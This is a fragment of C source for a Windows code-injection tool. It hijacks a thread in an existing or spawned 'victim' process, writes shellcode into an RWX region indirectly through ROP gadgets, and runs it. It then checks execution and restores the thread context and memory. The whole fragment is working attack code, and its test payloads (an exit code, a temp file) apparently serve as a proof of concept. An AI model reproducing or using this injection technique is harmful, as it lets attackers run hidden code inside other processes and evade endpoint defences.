                    (unsigned long)timeout_ms);
            goto cleanup;
        }
        if (wait_res != WAIT_OBJECT_0) {
            fprintf(stderr, "[-] WaitForSingleObject failed (result %lu, error %lu)\n",
                    (unsigned long)wait_res, GetLastError());
            goto cleanup;
        }
        process_exited = 1;
        GetExitCodeProcess(h_proc, &process_code);
        printf("[+] target process exited, exit code=%lu\n", (unsigned long)process_code);
        if (process_code != 42) {
            fprintf(stderr, "[-] expected target exit code 42, got %lu\n",
                    (unsigned long)process_code);
            goto cleanup;
        }
        printf("[+] verified target terminated by LOTP-executed shellcode with exit code 42\n");
    } else {
        int exited_during_wait = 0;
        if (!wait_for_completion_marker(h_proc, (LPVOID)(ULONG_PTR)layout.marker_addr,
                                        timeout_ms, &exited_during_wait)) {
            if (exited_during_wait) {
                process_exited = 1;
                GetExitCodeProcess(h_proc, &process_code);
                fprintf(stderr, "[-] target process exited before LOTP completion marker "
                                "(exit code %lu)\n", (unsigned long)process_code);
            } else {
                fprintf(stderr, "[-] LOTP chain did not complete within %lu ms "
                                "(precondition may be missing or target thread could not run "
                                "the ROP chain; try --thread-id TID for a known idle/waiting "
                                "thread)\n", (unsigned long)timeout_ms);
                fprintf(stderr, "[*] cleanup cannot safely restore the existing RWX region "
                                "while the resumed thread may still execute the staged "
                                "ROP/stubs\n");
            }
            goto cleanup;
        }
        marker_seen = 1;
        printf("[+] restore stub ran: completion marker 0x%08lx written; NtContinue restoring "
               "original context\n", (unsigned long)COMPLETION_MARKER);

        /* Read back the payload area before restoring the RWX backup: it should
         * contain the shellcode written indirectly by the gadget. */
        check_buf = (BYTE *)malloc(sc_size);
        if (check_buf &&
            ReadProcessMemory(h_proc, (LPCVOID)(ULONG_PTR)layout.shell_addr,
                              check_buf, sc_size, &written) &&
            written == sc_size) {
            if (memcmp(check_buf, sc, sc_size) == 0) {
                printf("[+] verified shellcode bytes at 0x%p match payload (%lu bytes written "
                       "indirectly via %lu gadget write(s))\n",
                       (void *)(ULONG_PTR)layout.shell_addr, (unsigned long)sc_size,
                       (unsigned long)layout.num_chunks);
            } else {
                printf("[*] note: shellcode area differs from payload now (it may have "
                       "self-modified during execution)\n");
            }
        } else {
            printf("[*] note: could not read back shellcode area for indirect-write verification\n");
        }

        /* Give NtContinue time to restore the context before putting the
         * original RWX bytes back (the restore stub/context live there). */
        Sleep(RESTORE_SETTLE_MS);

        if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
            process_exited = 1;
            GetExitCodeProcess(h_proc, &process_code);
            printf("[+] target process exited during restore settle, exit code=%lu\n",
                   (unsigned long)process_code);
        } else {
            printf("[+] target process still running; original context restored\n");
        }

        if (!process_exited) {
            if (!WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)layout.region_base,
                                    region_backup, layout.used_span, &written) ||
                written != layout.used_span) {
                fprintf(stderr, "[-] failed to restore original RWX bytes at 0x%p "
                                "(error %lu, wrote %lu/%lu)\n",
                        (void *)(ULONG_PTR)layout.region_base, GetLastError(),
                        (unsigned long)written, (unsigned long)layout.used_span);
                goto cleanup;
            }
            region_modified = 0;
            printf("[+] restored original RWX bytes: 0x%p..0x%p (%lu bytes backed up and restored)\n",
                   (void *)(ULONG_PTR)layout.region_base,
                   (void *)(ULONG_PTR)(layout.region_base + layout.used_span),
                   (unsigned long)layout.used_span);
        }

        if (result_check && strcmp(result_check, "create_temp_file") == 0) {
            WCHAR path[MAX_PATH + 64];
            char path_ascii[MAX_PATH + 128];
            if (build_temp_file_path(path, sizeof(path) / sizeof(path[0]), target_pid) &&
                GetFileAttributesW(path) != INVALID_FILE_ATTRIBUTES) {
                wide_to_narrow(path, path_ascii, sizeof(path_ascii));
                printf("[+] verified temp file created: %s\n", path_ascii);
            } else {
                fprintf(stderr, "[-] expected temp file not found for pid %lu\n",
                        (unsigned long)target_pid);
                goto cleanup;
            }
        } else if (result_check && strcmp(result_check, "print_message") == 0) {
            if (spawned) {
                printf("[+] print_message executed (output appears on inherited stdout)\n");
            } else {
                printf("[*] print_message executed on existing --pid target; delivery is not "
                       "remotely verifiable (use create_temp_file to verify)\n");
            }
        } else {
            printf("[+] shellcode executed and returned via restore stub\n");
        }
    }

    rc = 0;

cleanup:
    /* If the thread is still suspended, undo our hijack before resuming it. */
    if (h_thread && suspended && !resumed) {
        if (context_hijacked && orig_valid) {
            if (SetThreadContext(h_thread, &orig_ctx)) {
                printf("[*] restored original thread context before resume\n");
            } else {
                fprintf(stderr, "[-] failed to restore original thread context (error %lu)\n",
                        GetLastError());
            }
        }
        if (region_modified && region_backed_up && h_proc && !process_exited) {
            if (WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)layout.region_base,
                                   region_backup, layout.used_span, &written) &&
                written == layout.used_span) {
                region_modified = 0;
                printf("[*] restored original RWX bytes after aborting hijack\n");
            } else {
                fprintf(stderr, "[-] failed to restore original RWX bytes during cleanup "
                                "(error %lu)\n", GetLastError());
            }
        }
        if (ResumeThread(h_thread) != (DWORD)-1) {
            printf("[*] resumed suspended thread after aborting hijack\n");
        } else {
            fprintf(stderr, "[-] ResumeThread during cleanup failed (error %lu)\n", GetLastError());
        }
    }

    if (h_proc && !process_exited && region_modified && region_backed_up) {
        printf("[*] cleanup: leaving existing RWX region at 0x%p modified (backup not restored "
               "because hijacked thread may still reference staged ROP/stubs/stack)\n",
               (void *)(ULONG_PTR)layout.region_base);
    }

    free_thread_set(&threads);
    if (h_proc) CloseHandle(h_proc);

    if (spawned && !keep_victim) {
        if (!process_exited && pi.hProcess) {
            printf("[*] cleanup: terminating spawned victim pid=%lu\n",
                   (unsigned long)target_pid);
            TerminateProcess(pi.hProcess, 0);
        }
        if (pi.hThread)  CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    } else if (spawned && pi.hThread) {
        CloseHandle(pi.hThread);
        if (pi.hProcess) CloseHandle(pi.hProcess);
    }

    if (!spawned) {
        if (region_modified) {
            printf("[*] cleanup: handles closed; existing target left running but its RWX "
                   "region was left modified\n");
        } else {
            printf("[*] cleanup: handles closed; existing target left running with original "
                   "RWX bytes and thread context restored\n");
        }
    }

    free(check_buf);
    free(stubs_buf);
    free(rop_buf);
    free(region_backup);
    free_rwx_list(&rwx_list);
    free_module_list(&modules);
    if (sc_owned) {
        free((void *)sc);
    }

    (void)marker_seen;
    return rc;
}
